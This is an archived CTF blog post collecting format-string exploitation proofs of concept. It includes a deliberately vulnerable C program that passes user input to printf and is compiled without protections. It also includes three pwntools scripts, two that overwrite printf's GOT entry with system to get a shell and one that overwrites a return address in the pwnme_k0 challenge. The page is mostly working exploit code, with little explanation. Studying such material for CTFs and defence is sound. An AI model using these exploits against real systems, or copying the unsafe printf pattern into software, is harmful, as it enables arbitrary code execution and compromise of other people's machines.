---
title: pwn fmt
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2022/10/23/%E4%B9%8B%E5%89%8D%E7%9A%84/pwn-fmt
published_at: '2022-10-23'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags: []
summary: This article will record some poc for pwn fmt. vul.c compile command pwnmek0 <https://eternalsakura13.com/2018/03/19/pwnme/>
license: 版权归原作者所有
content_hash: sha256:0f9284caf05c3b13437157c4d9d48983fc62a0e5f5ed70a10e0c113cb1b710ca
---

> **原文标题**：pwn fmt
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2022/10/23/%E4%B9%8B%E5%89%8D%E7%9A%84/pwn-fmt>
> **发布日期**：2022-10-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

This article will record some poc for pwn fmt.

## hijack GOT

vul.c

```c
#include<stdio.h>
void main() {
    char str[1024];
    while(1) {
        memset(str, '\0', 1024);
        read(0, str, 1024);
        printf(str);
        fflush(stdout);
    }
}
```

compile command

```
gcc -m32 -fno-stack-protector -no-pie vul.c -o vul
```

### exp1

```python
from pwn import *
elf=ELF("./vul")
r=process('./vul')
libc=ELF('/lib/i386-linux-gnu/libc.so.6')

def exec_fmt(payload):
    r.sendline(payload)
    info=r.recv()
    return info
auto=FmtStr(exec_fmt)
offset=auto.offset
print("offset: "+str(offset))

#get printf got addr
printf_got=elf.got['printf']
print("printf_got=>{}".format(hex(printf_got)))

#get printf virtu addr
payload=p32(printf_got)+'%{}$s'.format(offset)
print("get printf virtu addr poc: {}".format(payload))
r.sendline(payload)
printf_addr=u32(r.recv()[4:8])
print("get printf virtu addr: {}".format(hex(printf_addr)))

#get system virtu addr
system_addr=printf_addr-(libc.symbols['printf']-libc.symbols['system'])
print("get system virtu addr: {}".format(hex(system_addr)))

payload=fmtstr_payload(offset,{printf_got:system_addr})
r.send(payload)
r.send("/bin/sh")
r.recv()
r.interactive()
```

### exp2

```python
#encoding=utf-8
from pwn import *

elf=ELF("./vul")
r=process('./vul')
libc=ELF('/lib/i386-linux-gnu/libc.so.6')

def exec_fmt(payload):
    r.sendline(payload)
    info=r.recv()
    return info
auto=FmtStr(exec_fmt)
offset=auto.offset
print("offset: "+str(offset))

#get printf got addr
printf_got=elf.got['printf']
print("printf_got=>{}".format(hex(printf_got)))

#get printf virtu addr
payload=p32(printf_got)+'%{}$s'.format(offset)
print("get printf virtu addr poc: {}".format(payload))
r.sendline(payload)
printf_addr=u32(r.recv()[4:8])
print("get printf virtu addr: {}".format(hex(printf_addr)))

#get system virtu addr
system_addr=printf_addr-(libc.symbols['printf']-libc.symbols['system'])
print("get system virtu addr: {}".format(hex(system_addr)))

def fmt(prev, word, index):
    if prev < word:
        result = word - prev
        fmtstr = "%" + str(result) + "c"
    elif prev == word:
        result = 0
    else:
        result = 256 + word - prev
        fmtstr = "%" + str(result) + "c"
    fmtstr += "%" + str(index) + "$hhn"
    return fmtstr

# offset 表示要覆盖的地址最初的偏移
# size 表示机器字长
# addr 表示将要覆盖的地址。
# target 表示我们要覆盖为的目的变量值。
def fmt_str(offset, size, addr, target):
    payload = ""
    for i in range(4):
        if size == 4:
            payload += p32(addr + i)
        else:
            payload += p64(addr + i)
    prev = len(payload)
    for i in range(4):
        payload += fmt(prev, (target >> i * 8) & 0xff, offset + i)
        prev = (target >> i * 8) & 0xff
    return payload

payload=fmt_str(offset,4,printf_got,system_addr)

print("overwriter printf_got poc: {}".format(payload))
r.send(payload)
r.send("/bin/sh")
r.recv()
r.interactive()
```

## hijack retaddr

[pwnme_k0](pwnme_k0 "pwnme_k0")

### exp1

```python
from pwn import *
# context.log_level = 'debug'
elf=ELF('./pwnme_k0')
p=process('./pwnme_k0')
# gdb.attach(p,'break *0x400B39')
p.recvuntil('Input your username(max lenth:20):')
p.sendline('a'*8)
p.recvuntil('Input your password(max lenth:20):')
p.sendline('%6$p')
p.recvuntil('>')
p.sendline('1')
data=p.recvuntil('>')
data=data.split('\n')[1]
leak_addr=int(data,16)-0x38
# print hex(leak_addr)
p.sendline('2')
p.recvuntil('please input new username(max lenth:20):')
p.sendline('b'*8)
p.recvuntil('please input new password(max lenth:20):')
payload = "%2214u%12$hn"
payload += p64(leak_addr)
p.send(payload)
p.recvuntil('>')
p.sendline('1')
p.interactive()
```

<https://eternalsakura13.com/2018/03/19/pwnme/>
